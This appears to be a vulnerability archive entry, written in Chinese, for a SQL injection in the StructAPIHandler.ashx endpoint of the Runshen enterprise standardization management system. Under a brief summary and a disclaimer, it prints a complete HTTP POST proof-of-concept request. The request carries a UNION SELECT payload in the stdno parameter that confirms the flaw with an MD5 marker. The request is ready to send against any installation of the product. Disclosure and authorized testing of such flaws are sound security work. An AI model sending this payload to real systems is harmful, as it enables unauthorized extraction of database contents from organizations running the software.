---
title: 润申企业标准化管理系统StructAPIHandler.ashx SQL注入
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 润申企业标准化管理系统
published: '2025-11-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10357.html
biupoc_url: https://poc.biu.life/ti/LrShgMJYrV7X_cF8rrhJkJohTDFRGV2mDLpcwj75EmM83EV7_0Q5gHBAMxLfh55U99XZFEvb3VEd7zWe-vnkw1XyzRxsuIbLWj3XVf8gIDhmIMlSBYZJaHKrig
references:
- https://www.ddpoc.com/DVB-2025-10357.html
- https://www.gm7.org/archives/3884
- https://cn-sec.com/archives/4717710.html
- https://www.gm7.org/archives/32778
- https://zone.ci/vulns/msec/307846.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-22507
---

# 润申企业标准化管理系统StructAPIHandler.ashx SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LrShgMJYrV7X_cF8rrhJkJohTDFRGV2mDLpcwj75EmM83EV7_0Q5gHBAMxLfh55U99XZFEvb3VEd7zWe-vnkw1XyzRxsuIbLWj3XVf8gIDhmIMlSBYZJaHKrig) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：润申企业标准化管理系统
- **收录日期**：2025-11-19
- **PoC 状态**：Public

## 描述

润申企业标准化管理系统StructAPIHandler.ashx SQL注入，攻击者可通过该漏洞获取数据库敏感数据。

## PoC

```http
POST /PDCA/ashx/StructAPIHandler.ashx?action=GetQiang HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 168
Content-Type: application/x-www-form-urlencoded
Cookie: 
Accept-Encoding: gzip

stdno=-1 union select 1,2,3,4,5,6,7,8,sys.fn_sqlvarbasetostr(HashBytes(%27MD5%27,%27jyywqlnd%27)),10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29,30,31,32--
```

独立文件：[`pocs/2025/2025_润申企业标准化管理系统structapihandler-ashx-sql注入.http`](../../pocs/2025/2025_润申企业标准化管理系统structapihandler-ashx-sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10357.html
- https://www.gm7.org/archives/3884
- https://cn-sec.com/archives/4717710.html
- https://www.gm7.org/archives/32778
- https://zone.ci/vulns/msec/307846.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-22507
